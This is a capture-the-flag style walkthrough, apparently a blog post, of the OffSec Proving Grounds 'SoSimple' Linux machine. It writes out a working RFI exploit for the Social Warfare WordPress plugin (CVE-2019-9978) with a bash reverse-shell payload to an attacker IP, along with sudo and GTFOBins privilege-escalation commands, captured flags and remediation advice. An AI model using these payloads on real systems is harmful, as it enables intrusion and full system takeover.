---
layout: post
title: "Offsec Proving Grounds - Sosimple Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-12-01
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, wordpress, rfi, cve-2019-9978, ssh-key-exposure, sudo-misconfiguration, gtfobins, privesc]
img: ":2025-12-01-sosimple/thumbnail.png"
image_viewer_on: false
image_lazy_loader_on: false
---

## Overview

**sosimple** — Linux · Intermediate Difficulty

Attack surface: multiple vulnerability classes.

**local.txt:** `20767980f08497ad242cb72782ed1557`
**proof.txt:** *(obtained)*

# SoSimple — OSCP Exam Report

**Target IP:** 192.168.131.78
**Attack Machine IP:** 192.168.45.188

---

## 1. Executive Summary

SoSimple is a Linux machine on the Offensive Security Proving Grounds that chains four distinct vulnerabilities across three privilege boundaries. Initial access was achieved by exploiting an unauthenticated **Remote File Inclusion (RFI)** vulnerability in the Social Warfare WordPress plugin (CVE-2019-9978), yielding a shell as `www-data`. Lateral movement to the `max` user was accomplished by reading a world-accessible, passwordless SSH private key stored in that user's home directory. From `max`, a misconfigured `sudo` rule allowed the execution of `/usr/sbin/service` as `steven` without a password — a GTFOBins-documented path to arbitrary command execution. Finally, `steven` held a `sudo` rule granting passwordless execution of a script residing in a directory he owned and could write to, enabling shell script injection and a clean escalation to `root`.

---

## 2. Environment and Scope

| Field | Value |
|---|---|
| Target Name | SoSimple |
| Target IP | 192.168.131.78 |
| Attack Machine | Kali Linux — 192.168.45.188 |
| Platform | Offensive Security Proving Grounds (Linux) |
| OS (Target) | Ubuntu (Apache 2.4.41, OpenSSH 8.2p1) |
| Primary Tools | rustscan, WPScan, curl, netcat, ssh |

---

## 3. Reconnaissance

### 3.1 Port Scan

I conducted a full-range port scan using rustscan, passing Nmap service and version detection flags through the `--` delimiter. The `--ulimit 5000` flag increases the file descriptor limit to allow rustscan to probe all 65535 ports at speed without false negatives from resource exhaustion.

```bash
rustscan -a 192.168.131.78 --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

| Port | Protocol | Service | Version |
|---|---|---|---|
| 22 | TCP | SSH | OpenSSH 8.2p1 Ubuntu |
| 80 | TCP | HTTP | Apache 2.4.41 (Ubuntu) |

The attack surface is small. Port 22 (SSH) is noted for potential key-based access later; port 80 is the primary entry vector. Apache 2.4.41 is a modern enough version that the HTTP server itself is unlikely to be the vulnerability — the focus shifts to whatever application is running on top of it.

### 3.2 Web Enumeration

Port 80 presented a WordPress installation reachable under the `/wordpress/` subdirectory. I ran WPScan with two enumeration modes — `u` for user accounts and `p` for installed plugins — using 10 threads to accelerate the scan without triggering basic rate limiting.

```bash
wpscan --url http://192.168.131.78 --enumerate u,p -t 10
```

WPScan returned the following findings of note:

- **Plugin:** `social-warfare` version **3.5.0** — flagged as vulnerable to CVE-2019-9978 (unauthenticated RFI)
- **Plugin:** `simple-cart-solution` version **0.2.0** — no known unauthenticated exploits
- **Users:** `admin`, `max`

The presence of `social-warfare 3.5.0` immediately focuses the engagement. CVE-2019-9978 is an unauthenticated vulnerability, meaning credentials are not required. The `simple-cart-solution` plugin was deprioritized — it carries no known unauthenticated exploit path and would require credentials to pursue further. The user enumeration finding (`admin`, `max`) is filed for later reference; `max` will appear again during privilege escalation.

---

## 4. Vulnerability Analysis

### 4.1 CVE-2019-9978 — Social Warfare Plugin RFI (WordPress)

**Vulnerability class:** Remote File Inclusion (RFI) / Server-Side Code Execution
**CWE:** CWE-98 — Improper Control of Filename for Include/Require Statement in PHP Program
**Affected version:** Social Warfare <= 3.5.3

The Social Warfare plugin for WordPress contained a function that accepted a user-supplied URL via the `swp_url` GET parameter when `swp_debug=load_options` was set. The plugin fetched the remote file and passed its contents through PHP's `eval()`. Critically, the function extracted only content enclosed within `<pre>` tags — which means the payload does not use standard PHP open/close tags (`<?php ?>`). Instead, raw PHP code is wrapped in `<pre>` and evaluated directly.

This is significant because: (1) no authentication is required to reach `admin-post.php`, which is a standard WordPress AJAX endpoint accessible to unauthenticated users; and (2) the plugin made no attempt to validate or sanitize the remote URL or the content it retrieved. The result is arbitrary code execution as the web server user (`www-data`).

This vulnerability was publicly disclosed in March 2019 and is documented in the National Vulnerability Database under CVE-2019-9978. A PoC was published and is available on Exploit-DB (EDB-ID: 46794).

### 4.2 Passwordless SSH Key Exposure

**Vulnerability class:** Insecure Credential Storage / Improper File Permissions (CWE-256)

A passwordless RSA private key was present in `/home/max/.ssh/id_rsa` and was readable from the `www-data` context. This is a configuration error — SSH private keys should be owner-readable only (mode `600`), and passphrase protection provides a second layer of defense if file permissions are misconfigured. Neither control was in place.

### 4.3 Misconfigured `sudo` Rule — `/usr/sbin/service` as `steven`

**Vulnerability class:** Privilege Escalation via Sudo Misconfiguration (CWE-269)

The `max` user was permitted to run `/usr/sbin/service` as `steven` with `NOPASSWD`. The `service` utility constructs an argument path of the form `/etc/init.d/<argument>` and executes it. By supplying a path traversal sequence as the argument, the resolved path points to `/bin/bash`, which `service` then executes. This behavior is documented in GTFOBins under the `service` entry.

### 4.4 Writable Directory for a `sudo`-Permitted Script

**Vulnerability class:** Privilege Escalation via Writable Sudo Script Path (CWE-732)

The `steven` user held a `sudo` rule granting passwordless execution of `/opt/tools/server-health.sh` as `root`. The file did not exist. Crucially, `steven` owned the `/opt` directory and therefore had write access to create `/opt/tools/` and its contents. Because `sudo` does not validate whether the target script is trustworthy — only whether the invoking user is permitted to run it — writing a malicious script to that path and running it via `sudo` yields a root shell.

---

## 5. Exploitation — Initial Access

### Step 1: Create the RFI Payload

I created a payload file named `p.txt` on the Kali attack machine. The content is wrapped in `<pre>` tags as required by the Social Warfare plugin's eval extraction logic — standard PHP open/close tags are not used here because the plugin's code strips them out before passing to `eval()`. The payload issues a bash reverse shell back to the attack machine on port 4444.

```
<pre>system("bash -c 'bash -i >& /dev/tcp/192.168.45.188/4444 0>&1'")</pre>
```

### Step 2: Serve the Payload File

I started a Python HTTP server on port 80 of the attack machine to make `p.txt` available for the target to fetch.

```bash
python3 -m http.server 80
```

### Step 3: Start a Reverse Shell Listener

```bash
nc -lvnp 4444
```

### Step 4: Trigger the RFI

I triggered the vulnerability via curl. The URL is quoted to prevent the shell from interpreting the `&` as a background operator, which would silently drop the `swp_url` parameter.

```bash
curl -s "http://192.168.131.78/wordpress/wp-admin/admin-post.php?swp_debug=load_options&swp_url=http://192.168.45.188/p.txt"
```

The plugin fetched `p.txt`, extracted the content inside `<pre>` tags, passed it to `eval()`, and executed the `system()` call. A shell landed as `www-data`.

**local.txt:** `20767980f08497ad242cb72782ed1557`

---

## 6. Privilege Escalation

### 6.1 www-data → max (Passwordless SSH Key)

After landing as `www-data`, I enumerated home directories. I found that `/home/max/.ssh/` was accessible and contained a private key readable by the current user.

```bash
ls -la /home/max/.ssh/
cat /home/max/.ssh/id_rsa
```

I copied the key to the attack machine. The simplest approach from the `www-data` shell is to print the key and copy-paste it into a local file, or transfer it with `scp` if credentials are available. I saved it as `id_rsa` on Kali, then set the correct permissions — SSH will refuse to use a key file that is world-readable:

```bash
# On attack machine — save key content, then:
chmod 600 id_rsa
ssh -i id_rsa max@192.168.131.78
```

Shell obtained as `max`.

### 6.2 max → steven (GTFOBins: `service`)

I checked `max`'s sudo privileges immediately upon gaining the shell.

```bash
sudo -l
```

Output:

```
(steven) NOPASSWD: /usr/sbin/service
```

The `service` binary is listed on GTFOBins as a sudo escalation vector. When passed an argument, `service` constructs the path `/etc/init.d/<argument>` and attempts to execute it. A path traversal argument allows pointing this execution at any binary on the system. The sequence `../../../../bin/bash` resolves from `/etc/init.d/` back to `/bin/bash`.

```bash
sudo -u steven /usr/sbin/service ../../../../bin/bash
```

Shell obtained as `steven`.

### 6.3 steven → root (Writable Sudo Script Path)

I checked `steven`'s sudo privileges.

```bash
sudo -l
```

Output:

```
(root) NOPASSWD: /opt/tools/server-health.sh
```

The script path `/opt/tools/server-health.sh` did not exist. I confirmed that `steven` owned `/opt` and therefore had write access to create subdirectories and files within it. I created the directory and wrote a minimal shell script that spawns bash, made it executable, and invoked it via `sudo`.

```bash
mkdir /opt/tools
echo '#!/bin/bash' > /opt/tools/server-health.sh
echo 'bash' >> /opt/tools/server-health.sh
chmod +x /opt/tools/server-health.sh
sudo /opt/tools/server-health.sh
```

Root shell obtained.

---

## 7. Flags / Proof of Compromise

**local.txt** (captured as `www-data` after initial RFI exploitation):

```
20767980f08497ad242cb72782ed1557
```

**proof.txt** (captured as `root` following full privilege escalation chain):

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
lab-pg-20-ubuntu20-sosimple1-245-081
root
2e5ad4bd20c2ce00f5ea1dc0ce00d206
```

---

## 8. Remediation Recommendations

| Finding | Severity | Recommendation |
|---|---|---|
| Social Warfare 3.5.0 RFI (CVE-2019-9978) | Critical | Update Social Warfare to 3.5.4 or later. Disable or remove plugins that are not actively maintained. Apply WordPress auto-update policies for plugins. |
| Passwordless SSH key in world-readable location | High | Set `/home/max/.ssh/` to mode `700` and `id_rsa` to mode `600`. Require a passphrase on all SSH private keys. Rotate the exposed key immediately. |
| `sudo` rule permitting `service` as another user | High | Remove the `(steven) NOPASSWD: /usr/sbin/service` rule. If service management delegation is required, restrict it to specific, named service units rather than the `service` wrapper binary. |
| `sudo` rule pointing to a path writable by the invoking user | Critical | Remove the `(root) NOPASSWD: /opt/tools/server-health.sh` rule, or change ownership of `/opt` to `root` with mode `755`. Ensure any script granted `sudo` execution rights is owned by `root`, not writable by the invoking user, and audited regularly. |

---

## 9. References

- CVE-2019-9978 — NVD Advisory: <https://nvd.nist.gov/vuln/detail/CVE-2019-9978>
- Exploit-DB EDB-ID 46794 — Social Warfare RFI PoC: <https://www.exploit-db.com/exploits/46794>
- GTFOBins — service: <https://gtfobins.github.io/gtfobins/service/>
- CWE-98: <https://cwe.mitre.org/data/definitions/98.html>
- CWE-256: <https://cwe.mitre.org/data/definitions/256.html>
- CWE-732: <https://cwe.mitre.org/data/definitions/732.html>
- CWE-269: <https://cwe.mitre.org/data/definitions/269.html>
